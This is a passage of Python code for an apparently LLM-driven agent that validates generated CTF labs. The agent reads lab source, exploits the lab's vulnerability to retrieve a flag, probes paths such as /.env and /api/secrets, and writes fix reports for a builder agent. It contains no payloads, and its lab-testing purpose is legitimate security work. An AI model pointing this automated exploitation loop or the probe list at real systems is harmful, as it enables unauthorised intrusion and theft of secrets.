                    return "ERROR: 'container' and 'cmd' arguments are required."
                result = docker_exec(container, cmd)
                return result.replace(flag, "[REDACTED_FLAG]") if flag else result
            elif tool_name == "docker_logs":
                container = args.get("container", "")
                if not container:
                    return "ERROR: 'container' argument is required."
                tail = int(args.get("tail", 50))
                return docker_logs(container, tail)
            elif tool_name == "docker_ps":
                return docker_ps(args.get("filter_name", ""))
            elif tool_name == "docker_inspect":
                container = args.get("container", "")
                if not container:
                    return "ERROR: 'container' argument is required."
                return docker_inspect(container)
        except ImportError:
            return "ERROR: Docker tools not available."
        except Exception as e:
            return f"ERROR: {tool_name} failed: {e}"

    else:
        return f"ERROR: Unknown tool '{tool_name}'. Available: {', '.join(VALIDATOR_TOOLS.keys())}, PASS, FAIL"


# ── Debug Logger ─────────────────────────────────────────────────────────────

class ValidatorDebugLogger:
    """Simple file logger for the validation session."""

    def __init__(self, log_path: Path):
        self.log_path = log_path
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        self._handle = self.log_path.open("a", encoding="utf-8")
        self._write(f"\n{'═' * 70}")
        self._write("  LIGHTWEIGHT VALIDATOR SESSION STARTED")
        self._write(f"{'═' * 70}")
        self._write(f"Timestamp: {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}")

    def _write(self, text: str):
        try:
            self._handle.write(text + "\n")
            self._handle.flush()
        except Exception:
            pass

    def log_iteration(self, iteration: int, tool_name: str, args: dict, output: str):
        self._write(f"\n── Iteration {iteration} ──")
        self._write(f"Tool: {tool_name}")
        self._write(f"Args: {json.dumps(args, indent=2, default=str)[:500]}")
        self._write(f"Output: {output[:16000]}")

    def log_llm(self, role: str, content: str):
        self._write(f"\n[LLM {role.upper()}]")
        self._write(content[:2000])

    def log_result(self, validated: bool, found_flag: bool, elapsed: float, details: str):
        self._write(f"\n{'═' * 70}")
        self._write(f"  RESULT: {'✅ PASS' if validated else '❌ FAIL'}")
        self._write(f"  Flag found: {found_flag}")
        self._write(f"  Elapsed: {elapsed:.1f}s")
        self._write(f"  Details: {details}")
        self._write(f"{'═' * 70}")

    def close(self):
        try:
            self._handle.close()
        except Exception:
            pass


# ── Core Validator ───────────────────────────────────────────────────────────

class HackerAgent:
    """
    White-box validation agent. Reads source code, crafts exploit, confirms flag.
    """

    def __init__(self, spec: dict, workspace_dir: str, service_url: str, sandbox=None):
        self.spec = spec
        self.workspace_dir = workspace_dir
        self.service_url = service_url
        self.sandbox = sandbox
        self.lab_id = spec.get("lab_id", "unknown")
        self.flag = spec.get("flag", "")
        self.timeout = VALIDATOR_TIMEOUT

        log_dir = Path(workspace_dir)
        self.log_path = log_dir / "validation_debug.log"
        self.debug_logger = ValidatorDebugLogger(self.log_path)

    def validate(self) -> dict:
        """Run the white-box validation loop."""
        logger.info(f"[Hacker Agent] ▶ Starting validation for lab {self.lab_id}")
        logger.info(f"[Hacker Agent]   Target URL    : {self.service_url}")
        logger.info(f"[Hacker Agent]   Workspace     : {self.workspace_dir}")
        logger.info(f"[Hacker Agent]   Vuln type     : {self.spec.get('vuln_type')}")
        logger.info(f"[Hacker Agent]   Max iterations: {MAX_VALIDATOR_ITERATIONS}")
        logger.info(f"[Hacker Agent]   Timeout       : {self.timeout}s")

        start = time.time()

        # Reset HTTP session for clean cookie state
        _reset_validator_session()
        _response_etag_cache.clear()

        # Check LLM health (Ollama needs explicit check; Bedrock/cloud are always ready)
        if _is_ollama():
            if not wait_for_ollama(max_wait=30):
                logger.warning("[Hacker Agent] Ollama unresponsive. Skipping validation.")
                return self._result(start, False, False, "ollama_unavailable",
                                    "Ollama is unresponsive. Skipping validation.")

        try:
            # ── Layer 3: Check for unintended flag exposure (pure Python, no LLM) ──
            exposure = self._check_unintended_exposure()
            if exposure:
                logger.warning(f"[Hacker Agent] ❌ UNINTENDED SOLUTION: {exposure}")
                self.debug_logger.log_result(False, True, time.time() - start, exposure)
                return self._result(start, False, True, "failed",
                                    f"UNINTENDED SOLUTION: {exposure}")

            return self._run_loop(start)
        except Exception as exc:
            logger.error(f"[Hacker Agent] ❌ Unexpected error: {exc}", exc_info=True)
            return self._result(start, False, False, "error", str(exc))
        finally:
            self.debug_logger.close()

    def _check_unintended_exposure(self) -> Optional[str]:
        """
        Layer 3: Probe the live service for common unintended flag exposures.
        Returns a description string if the flag is found, or None if clean.
        Pure Python — no LLM calls, ~2-3 seconds, zero VRAM cost.
        """
        import requests as req

        if not self.flag:
            return None

        logger.info("[Hacker Agent] 🔍 Running unintended-exposure check...")
        self.debug_logger._write("\n── Unintended Exposure Check ──")

        # 1. Static file probing
        static_paths = [
            "/flag.txt", "/flag", "/robots.txt", "/.env",
            "/static/flag.txt", "/public/flag.txt", "/assets/flag.txt",
            "/api/flag", "/internal/flag", "/debug",
        ]
        # For SSRF/cmdi/ssti, /internal/flag from localhost is the INTENDED path
        # so skip it in the unintended check
        vuln_type = self.spec.get("vuln_type", "")
        if vuln_type == "ssrf":
            static_paths = [p for p in static_paths if p != "/internal/flag"]
        if vuln_type in ("cmdi", "ssti"):
            static_paths = [p for p in static_paths if p != "/flag.txt"]

        for path in static_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found at {path} without exploitation (HTTP {resp.status_code})"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 2. HTML source inspection — check main pages for flag in body/comments
        html_paths = ["/", "/login", "/index.html", "/index"]
        for path in html_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found in HTML source at {path}"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 3. API enumeration — try obvious API paths
        api_paths = ["/api/users", "/api/admin", "/api/config",
                     "/api/secrets", "/api/user/1"]
        for path in api_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and self.flag in resp.text:
                    msg = f"Flag found at API endpoint {path} without exploitation"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        # 4. Directory listing — check if /static/ or /public/ returns a listing
        dir_paths = ["/static/", "/public/", "/assets/"]
        for path in dir_paths:
            try:
                resp = req.get(f"{self.service_url}{path}", timeout=5)
                if resp.status_code == 200 and ("flag" in resp.text.lower()
                                                  and self.flag in resp.text):
                    msg = f"Flag found via directory listing at {path}"
                    self.debug_logger._write(f"  ❌ {msg}")
                    return msg
            except Exception:
                pass

        self.debug_logger._write("  ✅ No unintended exposure found")
        logger.info("[Hacker Agent] ✅ Unintended-exposure check passed")
        return None

    def _run_loop(self, start: float) -> dict:
        """The main ReAct loop — read code, craft exploit, check flag."""
        # Clear the ETag cache for this new validation session
        _response_etag_cache.clear()
        
        strategy = getattr(self, "_strategy", "standard")
        system_prompt = _build_system_prompt(self.spec, self.service_url, strategy=strategy)

        messages = [
            {"role": "system", "content": system_prompt},
            {"role": "user", "content": (
                f"Validate the CTF lab at {self.service_url}.\n"
                f"The lab workspace is available for code analysis.\n"
                f"Start by listing all files, then read the key source files to "
                f"understand the '{self.spec.get('vuln_type')}' vulnerability.\n"
                f"Then exploit it and confirm the expected flag format: CTF{{...}}\n"
            )},
        ]

        exploit_attempts = 0
        # Track outputs from tool calls ONLY — used for accurate flag detection
        tool_outputs: list[str] = []

        for iteration in range(1, MAX_VALIDATOR_ITERATIONS + 1):
            # Wall-clock timeout check
            elapsed = time.time() - start
            if elapsed > self.timeout:
                logger.warning(f"[Hacker Agent] ⏰ Wall-clock timeout after {elapsed:.0f}s")
                self.debug_logger.log_result(False, False, elapsed, f"Timeout after {elapsed:.0f}s")
                reason = f"Validation timed out after {elapsed:.0f}s. The vulnerability was too difficult, the lab was broken, or the agent was caught in a loop."
                fix_report = self._generate_fix_report(messages, reason)
                return self._result(start, False, False, "timeout", reason, fix_report=fix_report)

            logger.info(f"[Hacker Agent] Iteration {iteration}/{MAX_VALIDATOR_ITERATIONS}")

            # Call LLM
            try:
                response = call_llm(
                    system_prompt=system_prompt,
                    user_prompt="",
                    temperature=0.3,
                    max_tokens=4096,
                    conversation=messages,
                    model_override=VALIDATOR_MODEL or None,
                    agent_label="validation_ai",
                )
            except Exception as e:
                logger.error(f"[Hacker Agent] LLM call failed: {e}")
                messages.append({"role": "user", "content": f"LLM error: {e}. Try again."})
                continue

            if not response:
                logger.warning("[Hacker Agent] Empty LLM response")
                messages.append({"role": "user", "content": "No response. Please output ONE <tool> block."})
                continue

            # Clean think blocks
            clean = re.sub(r"<think>.*?</think>", "", response, flags=re.DOTALL).strip()
            messages.append({"role": "assistant", "content": clean[:4000]})
            self.debug_logger.log_llm("assistant", clean[:2000])

            # ── Parse ALL tool calls in this response ─────────────────────
            # We execute them ONE BY ONE so the LLM gets feedback between each.
            # However, we only process the FIRST non-terminal tool to keep
            # the ReAct loop tight. If the LLM sends PASS/FAIL in a batch,
            # we respect the first terminal signal found.
            all_calls = _parse_all_tool_calls(clean)

            if not all_calls:
                logger.warning(f"[Hacker Agent] No tool call in iteration {iteration}")
                messages.append({
                    "role": "user",
                    "content": (
                        "Please output ONE tool call at a time using <tool></tool> and <args></args>.\n"
                        "Example: <tool>read_file</tool><args>{\"path\": \"app.py\"}</args>"
                    ),
                })
                continue

            logger.info(f"[Hacker Agent] LLM emitted {len(all_calls)} tool call(s): "
                        f"{[c[0] for c in all_calls]}")

            # Check for terminal signals anywhere in the batch first
            for tool_name, args in all_calls:
                if tool_name.upper() == "PASS":
                    summary = args.get("summary", "Vulnerability confirmed.")
                    found_flag = any(self.flag in o for o in tool_outputs)

                    # ── Semantic guard: reject PASS with negative language ──
                    _negative_phrases = [
                        "could not confirm", "unable to", "did not find",
                        "not confirmed", "cannot confirm", "couldn't confirm",
                        "failed to", "not exploitable", "not vulnerable",
                        "could not exploit", "no flag", "not found",
                        "incomplete", "was not completed",
                    ]
                    summary_lower = summary.lower()
                    has_negative = any(neg in summary_lower for neg in _negative_phrases)

                    if has_negative:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — summary contains negative language: {summary[:150]}"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. Your summary says you could NOT confirm the vulnerability. "
                                "PASS means the flag was found in a response. If you could not confirm it, call FAIL instead. "
                                "If you believe the exploit worked, try again and look for the flag string in the response."
                            ),
                        })
                        continue  # skip this PASS, continue the loop

                    if not found_flag and exploit_attempts > 0:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — flag never appeared in tool outputs"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. The flag string was never found in any HTTP response "
                                "or exploit script output. You must actually retrieve the flag before calling PASS. "
                                "Try a different exploit payload. If you truly cannot retrieve it, call FAIL."
                            ),
                        })
                        continue  # skip this PASS, continue the loop

                    if exploit_attempts == 0:
                        logger.warning(
                            f"[Hacker Agent] ⚠️ PASS REJECTED — no exploit attempts made"
                        )
                        messages.append({
                            "role": "user",
                            "content": (
                                "⚠️ Your PASS was REJECTED. You have not made any exploit attempts yet. "
                                "You must send at least one http_request or run_exploit_script to test the "
                                "vulnerability before calling PASS."
                            ),
                        })
                        continue

                    logger.info(f"[Hacker Agent] ✅ PASS — {summary}")
                    self.debug_logger.log_result(True, found_flag, time.time() - start, summary)
                    return self._result(start, True, found_flag, "passed", summary)

                if tool_name.upper() == "FAIL":
                    reason = args.get("reason", "Vulnerability could not be confirmed.")
                    logger.info(f"[Hacker Agent] ❌ FAIL — {reason}")
                    fix_report = self._generate_fix_report(messages, reason)
                    self.debug_logger.log_result(False, False, time.time() - start, reason)
                    self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
                    return self._result(start, False, False, "failed", reason, fix_report=fix_report)

            # Execute only the FIRST non-terminal tool call
            # (keep ReAct tight: one action → one observation)
            tool_name, args = all_calls[0]

            if len(all_calls) > 1:
                skipped = [c[0] for c in all_calls[1:]]
                logger.info(f"[Hacker Agent] Batch of {len(all_calls)} tools — executing only '{tool_name}', "
                            f"deferring: {skipped}")
                messages.append({
                    "role": "user",
                    "content": (
                        f"⚠️ You output {len(all_calls)} tool calls at once. "
                        f"Only '{tool_name}' was executed. "
                        f"Output ONE tool at a time and wait for the result before proceeding."
                    ),
                })

            # ── Track exploit attempts ────────────────────────────────────
            is_exploit = tool_name in ("http_request", "run_exploit_script")
            if is_exploit:
                exploit_attempts += 1
                logger.info(f"[Hacker Agent] Exploit attempt {exploit_attempts}/{MAX_EXPLOIT_ATTEMPTS}")

                if exploit_attempts > MAX_EXPLOIT_ATTEMPTS:
                    logger.warning("[Hacker Agent] Max exploit attempts reached — forcing FAIL")
                    reason = f"Exhausted {MAX_EXPLOIT_ATTEMPTS} exploit attempts without confirming the flag."
                    fix_report = self._generate_fix_report(messages, reason)
                    self.debug_logger.log_result(False, False, time.time() - start, reason)
                    self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
                    return self._result(start, False, False, "failed", reason, fix_report=fix_report)

            # ── Execute tool ──────────────────────────────────────────────
            output = _execute_tool(tool_name, args, self.workspace_dir, self.service_url, self.sandbox, self.flag)

            # Track ALL tool outputs for accurate flag detection (Bug 3 fix)
            tool_outputs.append(output)

            # Truncate for context (bumped from 2000 for frontier models)
            truncated = output[:16000] if len(output) > 16000 else output
            self.debug_logger.log_iteration(iteration, tool_name, args, truncated)
            logger.info(f"[Hacker Agent] 🛠 {tool_name} → {truncated[:200]}")

            messages.append({"role": "user", "content": f"[Observation]\n{truncated}"})

            # ── Auto-detect flag in output ────────────────────────────────
            if self.flag and self.flag in output and tool_name in ("http_request", "run_exploit_script"):
                logger.info(f"[Hacker Agent] 🏴 FLAG FOUND in {tool_name} output!")
                messages.append({
                    "role": "user",
                    "content": (
                        f"✅ The flag '{self.flag}' was found in the response! "
                        f"Call PASS now with a summary of how the exploit worked."
                    ),
                })

            # ── Remaining budget warning ──────────────────────────────────
            remaining = MAX_VALIDATOR_ITERATIONS - iteration
            if remaining == 3:
                messages.append({
                    "role": "user",
                    "content": "⚠️ Only 3 iterations remaining. Decide PASS or FAIL soon.",
                })
            elif remaining == 1:
                messages.append({
                    "role": "user",
                    "content": "🚨 LAST iteration! You MUST call PASS or FAIL now.",
                })

        # Exhausted iterations
        logger.warning(f"[Hacker Agent] Max iterations ({MAX_VALIDATOR_ITERATIONS}) reached.")
        reason = f"Reached iteration limit ({MAX_VALIDATOR_ITERATIONS}) without confirming the vulnerability."
        fix_report = self._generate_fix_report(messages, reason)
        self.debug_logger.log_result(False, False, time.time() - start, reason)
        self.debug_logger._write(f"\n── Builder Fix Report ──\n{fix_report}")
        return self._result(start, False, False, "failed", reason, fix_report=fix_report)

    # ── Fix report generator ─────────────────────────────────────────────

    def _generate_fix_report(self, messages: list, fail_reason: str) -> str:
        """
        After a FAIL, call the LLM one final time with the full conversation
        history to produce a structured code-level fix report for the builder.
        This report is forwarded by the orchestrator into the next generation retry.
        """
        logger.info("[Hacker Agent] 📋 Generating builder fix report...")
        fix_prompt = (
            f"The vulnerability validation FAILED.\n"
            f"Failure reason: {fail_reason}\n\n"
            f"You have already read the full source code of this CTF lab.\n"
            f"Based on your code analysis and all exploit attempts above, produce a PRECISE "
            f"fix report for the BUILDER AGENT so it can regenerate a correctly exploitable lab.\n\n"
            f"Format your response EXACTLY like this (no extra text, no markdown fences):\n"
            f"ROOT_CAUSE: <one-line explanation of the core bug in the lab code>\n"
            f"BROKEN_FILE: <filename(s) that contain the problem>\n"
            f"BROKEN_CODE: <the exact vulnerable code pattern or line that is wrong>\n"
            f"WHY_NOT_EXPLOITABLE: <why that code prevents exploitation>\n"
            f"FIX_REQUIRED: <exact concrete change the builder must make — be specific about code>"
        )
        try:
            report = call_llm(
                system_prompt=(
                    "You are a senior CTF lab reviewer. "
                    "Analyze the lab code you already read and produce a precise builder fix report."
                ),
                user_prompt=fix_prompt,
                temperature=0.1,
                max_tokens=1024,
                conversation=messages,
                model_override=VALIDATOR_MODEL or None,
                agent_label="validation_ai",
            )
            # Strip think tags if any
            import re as _re
            report = _re.sub(r"<think>.*?</think>", "", report or "", flags=_re.DOTALL).strip()
            # Reject if the model accidentally emitted a PASS/FAIL tool call instead of a report
            if report and "<tool>" not in report and "ROOT_CAUSE" in report:
                logger.info(f"[Hacker Agent] Fix report generated ({len(report)} chars)")
                return report
        except Exception as e:
            logger.warning(f"[Hacker Agent] Fix report generation failed: {e}")
        return f"ROOT_CAUSE: Unknown\nFAIL_REASON: {fail_reason}"

    # ── Result builder ───────────────────────────────────────────────────

    def _result(self, start: float, validated: bool, found_flag: bool,
                status: str, details: str, fix_report: str = "") -> dict:
        elapsed = round(time.time() - start, 2)
        return {
            "validated": validated,
            "found_flag": found_flag,
            "vuln_confirmed": validated,
            "vuln_count": 1 if validated else 0,
            "elapsed": elapsed,
            "details": details,
            "fix_report": fix_report,
            "log_path": str(self.log_path),
            "validation_status": status,
        }


# ── Public API (drop-in replacement for strix_validator.run_validation) ──────

def _run_auto_pass(spec: dict, workspace_dir: str, service_url: str) -> dict:
    """
    AUTO_PASS path: skip LLM validation entirely.
    Only runs the unintended-exposure sanity check + a service health check.
    Used for CVE/version-based vulns where the validator can't synthesize PoCs.
    """
    import requests as req

    start = time.time()
    flag = spec.get("flag", "")
    lab_id = spec.get("lab_id", "unknown")

    logger.info(f"[Hacker Agent] 🟢 AUTO_PASS strategy for lab {lab_id}")
    logger.info(f"[Hacker Agent]   Skipping LLM validation (CVE/version-based challenge)")

    # 1. Sanity check: make sure the flag isn't trivially exposed
    try:
        validator = HackerAgent(spec, workspace_dir, service_url)
        exposure = validator._check_unintended_exposure()
        validator.debug_logger.close()
        if exposure:
            logger.warning(f"[Hacker Agent] ❌ AUTO_PASS blocked — unintended exposure: {exposure}")
            return {
                "validated": False,
                "found_flag": True,
                "vuln_confirmed": False,
                "vuln_count": 0,
                "elapsed": round(time.time() - start, 2),
                "details": f"AUTO_PASS blocked: unintended flag exposure — {exposure}",
                "log_path": str(validator.log_path),
                "validation_status": "failed",
            }
    except Exception as e:
        logger.warning(f"[Hacker Agent] Sanity check error (non-blocking): {e}")

    # 2. Health check: is the service alive?
    service_alive = False
    try:
        resp = req.get(service_url, timeout=10)
        service_alive = resp.status_code < 500
        logger.info(f"[Hacker Agent] Health check: HTTP {resp.status_code} ({'alive' if service_alive else 'down'})")
    except Exception as e:
        logger.warning(f"[Hacker Agent] Health check failed: {e}")

    if not service_alive:
        logger.warning(f"[Hacker Agent] ❌ AUTO_PASS blocked — service not responding")
        return {
            "validated": False,
            "found_flag": False,
            "vuln_confirmed": False,
            "vuln_count": 0,
            "elapsed": round(time.time() - start, 2),
            "details": "AUTO_PASS blocked: service not responding",
            "log_path": "",
            "validation_status": "failed",
        }

    # All checks passed — auto-approve
    elapsed = round(time.time() - start, 2)
    logger.info(f"[Hacker Agent] ✅ AUTO_PASS approved in {elapsed}s (sanity OK, service alive)")
    return {
        "validated": True,
        "found_flag": False,
        "vuln_confirmed": True,
        "vuln_count": 1,
        "elapsed": elapsed,
        "details": (
            "Auto-passed: CVE/version-based challenge. "
            "Sanity check passed (no unintended flag exposure). "
            "Service is alive and responding."
        ),
        "log_path": "",
        "validation_status": "auto_passed",
    }


def run_validation(spec: dict, workspace_dir: str, service_url: str, sandbox=None) -> dict:
    """
    Top-level function called from orchestrator.py.
    Routes to the appropriate validation strategy based on the vuln category.
    Returns validation result dict. Never raises — all errors are soft-captured.
    """
    enabled = os.getenv("VALIDATOR_ENABLED", "true").lower() == "true"
    if not enabled:
        logger.info("[Hacker Agent] Validation disabled via VALIDATOR_ENABLED=false — skipping")
        return {
            "validated": False,
            "found_flag": False,
            "vuln_confirmed": False,
            "vuln_count": 0,
            "elapsed": 0.0,
            "details": "Validation disabled via VALIDATOR_ENABLED=false",
            "log_path": "",
            "validation_status": "skipped",
        }

    # ── Route based on category ──────────────────────────────────────────
    strategy = _classify_validation_strategy(spec)
    logger.info(f"[Hacker Agent] Validation strategy: {strategy.upper()} "
                f"(vuln_type={spec.get('vuln_type', 'None')})")

    if strategy == "auto_pass":
        return _run_auto_pass(spec, workspace_dir, service_url)

    try:
        validator = HackerAgent(spec, workspace_dir, service_url, sandbox)
        # Pass strategy to the validator so it can use guided hints
        validator._strategy = strategy
        return validator.validate()
    except Exception as exc:
        logger.error(f"[Hacker Agent] Fatal error in run_validation: {exc}", exc_info=True)
        return {
            "validated": False,
            "found_flag": False,
            "vuln_confirmed": False,
            "vuln_count": 0,
            "elapsed": 0.0,
            "details": f"Validator crashed: {exc}",
            "log_path": "",
            "validation_status": "error",
        }
